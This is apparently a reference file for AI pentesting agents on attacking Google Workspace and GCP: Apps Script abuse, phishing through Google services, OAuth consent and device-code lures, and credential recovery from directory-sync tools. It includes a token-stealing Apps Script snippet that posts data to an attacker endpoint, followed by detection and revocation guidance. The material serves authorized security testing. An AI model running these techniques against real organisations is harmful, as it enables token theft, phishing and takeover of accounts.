
# Cloud GCP Workspace — Apps Script, Phishing & Directory-Sync Bridge

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope list and ROE/severity caveats live in `references/workspace-pivoting-persistence.md` (and `cloud-gcp-methodology`). Companion references: `references/workspace-pivoting-persistence.md`.

## Google Apps Script abuse

Apps Script projects are either bound to a Docs/Sheets/Slides/Forms file
or created standalone. A script runs with the OAuth
authorization of whoever
**consented to run it**, not whoever currently has the file open — Editor
access to a document is enough to read/modify its bound script, but not to
hijack the authorization attached to an existing trigger.

**Leaking a live OAuth token.** Apps Script derives requested scopes from
what the code actually calls, not a static manifest — calling
`AdminDirectory.Users.list()`, `GmailApp.getInboxThreads()`, or
`DriveApp.getFiles()` inside a function forces those scopes into the
consent prompt. `ScriptApp.getOAuthToken()` then returns a live,
short-lived token carrying whatever scopes were just authorized, and
`UrlFetchApp.fetch()` (needs its own `script.external_request` scope)
exfiltrates it:

```javascript
function getToken() {
  var oauthToken = ScriptApp.getOAuthToken()
  var identityToken = ScriptApp.getIdentityToken() // null unless the openid scope was granted
  UrlFetchApp.fetch("https://<attacker-endpoint>/token", {
    method: "post", contentType: "application/json",
    payload: JSON.stringify({oauthToken, identityToken, email: Session.getEffectiveUser().getEmail()})
  })
}
```

The recovered token is redeemable directly against the matching REST API
while it's live (Gmail's `users.messages.list`, Calendar's `calendarList.list`, etc.).

**Installable triggers keep running as their creator.** An `onOpen`/
`onEdit` trigger only fires for editors (not viewers/commenters), and a
time-driven trigger fires on a schedule regardless of who's looking —
either way, the trigger executes with the authorization of whoever
created it, even after someone else with Editor access has since modified
the script's code. Adding a scope to the manifest doesn't grant it; the
original creator has to re-authorize (a manual run is enough) before the
trigger can use it, and a new trigger isn't required just because scopes
changed.

**Copying breaks triggers, sharing doesn't.** Changing a Drive share
link's trailing `/edit` to `/copy` duplicates the bound script's code but
drops its installable triggers — a copy needs fresh triggers authorized
by whoever owns the copy. A document that's shared rather than copied
keeps its original trigger, and that trigger's original authorization,
fully intact.

**Web app deployment.** A project exposing `doGet(e)`/`doPost(e)` can be
deployed with a public URL; the deployment setting decides whether it
executes as the deploying owner (every visitor rides the owner's
authorization) or as the accessing user (each visitor gets their own
consent prompt). This is also a phishing delivery mechanism — see the
Apps Script redirect technique below.

**Persistence.** A time-driven trigger on a project you control keeps
running under its authorized scopes without anyone reopening it (see
`references/workspace-pivoting-persistence.md` § Workspace persistence). Execution history and Project History are
visible to any Editor — don't treat trigger activity or code edits as silent.

## Google-platforms phishing

Any Workspace surface that can add or notify a user is a delivery channel, and
Google's own notification mail lends the lure legitimacy: a post as an open
**Group**'s address, a **Chat** Space named like "IT Support", a **Docs** share or
`@` mention (the recipient's settings can silence the mention's mail: check with a
test account), a **Calendar** event a few minutes out with
the lure in its description and the guest list hidden.

**Apps Script redirect.** A script deployed as a web app (`doGet()`
returning `HtmlService` output) gets a legitimate `script.google.com/
.../exec` URL — a `_top`/`_blank`-targeted, user-activated link inside
that output carries the victim to an external landing page while the
initial click stays on a Google domain. Current HTML Service sandboxing
blocks silent, automatic top-level redirects, so this needs a genuine
click, not a meta-refresh bounce. See Google Apps Script abuse above for
the deployment mechanics.

**OAuth consent phishing.** Register an OAuth client (Cloud Console →
OAuth consent screen → Credentials → Web application), request only the
scopes the pretext needs, and drive victims through what looks like a
normal "Login with Google" flow — approval hands over an access token
(and, if offline access was requested, a refresh token) scoped exactly as
configured. An app requesting sensitive/restricted scopes without Google
verification triggers an unverified-app warning; unverified/testing apps
are capped at 100 users — both constrain the pretext.

**Device-code lure: a small yield.** A device code does not take a Google account as
it does a Microsoft 365 one. Google's device grant allows only
`openid email profile`, `drive.appdata`, `drive.file`, `youtube` and `youtube.readonly`:
no Gmail, no Drive at large, no directory. Worth running only where the YouTube channel
or the tester app's own Drive files matter. With authorization and a consenting test
account: register a "TVs and Limited Input devices" client, `POST
https://oauth2.googleapis.com/device/code` with `client_id` and `scope`, have the user
enter the code at `google.com/device`, poll `https://oauth2.googleapis.com/token` with
`grant_type=urn:ietf:params:oauth:grant-type:device_code`. The returned `scope` is the
proof of reach; its refresh token lives on for those scopes alone. A web client asking
for broad scopes is consent phishing (above), a different flow.

**Detecting consent phishing after the fact.** Every OAuth authorization
lands as an `authorize` event in Admin Reports' OAuth Token Audit
Activity, carrying the client ID, app name, and granted scopes. Baseline
known client IDs first (`gam all users print tokens todrive`), then alert
on a client ID that's both new/rare *and* requesting a high-risk scope
(`https://mail.google.com/`, `.../auth/drive`, `.../auth/chat.messages`,
and similar bulk-access scopes). Revoke a confirmed-malicious grant with
`gam all users delete tokens clientId <client_id>` or from the Admin
Console's app access controls — the Trusted/Limited/Specific-data/Blocked
tiers already named in `references/workspace-pivoting-persistence.md` § "Workspace persistence" are the durable fix,
not just the incident-response step.

## Directory-sync bridge: GCDS, GCPW, GPS, and Admin Directory Sync

Four distinct Google components connect on-prem AD or Entra ID to
Workspace/GCP, each crossing the trust boundary at a different point with a
different credential shape — know which one(s) are deployed before assuming
a technique applies. Generic Windows secret-extraction (DPAPI, LSASS,
NTDS/DCSync) is `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`);
this section covers only the Google-side artifact.

**Google Cloud Directory Sync (GCDS)** is an on-prem server utility that
pushes users/groups one-way from LDAP/AD into the Workspace directory on
a schedule. It concentrates two credentials on a single machine: an
LDAP/AD account with directory-read access, and a Workspace **super-admin**
OAuth refresh token (scoped to `admin.directory.*`, group settings, and
licensing). Both are AES-encrypted in a local XML config file, with the
key and IV held in the registry next to it — recoverable together if you
can reach the file and the registry key. Compromising the config is
enough to mint Workspace users, add them to arbitrary groups (including
ones carrying GCP IAM bindings, see `references/workspace-pivoting-persistence.md` § Workspace-to-GCP pivoting), or
reset passwords, all with a super-admin-scoped grant authorized once and
never re-consented to.

**Google Credential Provider for Windows (GCPW)** turns a Windows logon
into Workspace token issuance — the reverse direction from GCDS, deployed
per-endpoint across the fleet rather than on one server. Each signed-in
user gets a DPAPI-protected refresh token cached under
`HKCU\SOFTWARE\Google\Accounts` and in the local Chrome profile, plus (if
password recovery is enabled) an LSASS-resident encrypted secret that
Chromium's escrow-service flow can turn back into the user's clear-text
Google password. GCPW refresh tokens are not device-bound — a token
pulled from one endpoint is redeemable against Google's OAuth token
endpoint from anywhere, so a
single compromised workstation yields standing, remote, Workspace-API-scoped
access for that user. Extraction (DPAPI unwrap, LSASS dump) is generic
`ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`); the
distinct part is the OAuth escrow exchange that turns the recovered blob
into a Workspace-side credential usable off the endpoint.

**Google Password Sync (GPS)** pushes AD password changes to the matching
Workspace account (one-way, AD → Workspace, no reverse writes). It runs
as a service, typically on a domain controller, authenticated either by a
per-DC OAuth admin grant or by a shared service-account JSON key scoped
to `admin.directory.user`. GPS installed on a DC extends DC-level trust
into a standing Workspace
"set any user's password" capability, and recovering just the GPS
registry/config secrets gives the same capability without a full DC
compromise.

**Admin Directory Sync** is Google's cloud-hosted alternative to
GCDS — no on-prem sync client, configured directly in the Admin console,
and it supports both AD (over VPN/Interconnect/VPC connector, using a
directory-read account plus a TLS client cert) and Entra ID (via OAuth
app consent with directory-read scope). It's one-way provisioning only —
no password sync, no writeback in either direction — so it doesn't
concentrate a high-privilege standing credential on a single reachable
host the way GCDS and GPS do. Whoever controls what gets synced controls
Workspace provisioning. If group sync is enabled and a synced group carries GCP IAM
bindings, creating or joining the matching source-directory group (AD or
Entra ID) is a path to inherit that GCP access once sync runs — the same
end state as the Google Groups pivot in `references/workspace-pivoting-persistence.md` § Workspace-to-GCP pivoting,
just triggered from the AD/Entra ID side instead of from inside Workspace.

**Testing considerations.** Treat any host running GCDS or GPS as
tier-0-adjacent — compromising it is equivalent to compromising a
super-admin-scoped Workspace grant, regardless of how low-privilege the
box looks otherwise. For GCPW, the interesting population is the whole
enrolled endpoint fleet, not a single server — a single unmanaged
workstation with local admin exposure is enough. For all four components,
confirm which OAuth scopes were actually granted at setup time (a
refresh token is only as powerful as its original grant, not the full
scope catalog) before treating a recovered token as equivalent to
super-admin.

## Next steps

- Domain-Wide Delegation config mechanics + JWT structure → `references/identity-oauth.md`
- Entra ID-side equivalent bridge (Connect/Cloud Sync, PTA, Seamless SSO) → `cloud-azure-methodology` `skill_ref('cloud-azure-methodology', 'hybrid-sync-auth-paths')`
- Windows credential extraction (DPAPI, LSASS, DCSync) → `ad-methodology` `skill_ref('ad-methodology', 'credential-access')`
- On-prem AD cross-domain/forest trusts → `ad-methodology` `skill_ref('ad-methodology', 'trusts')`
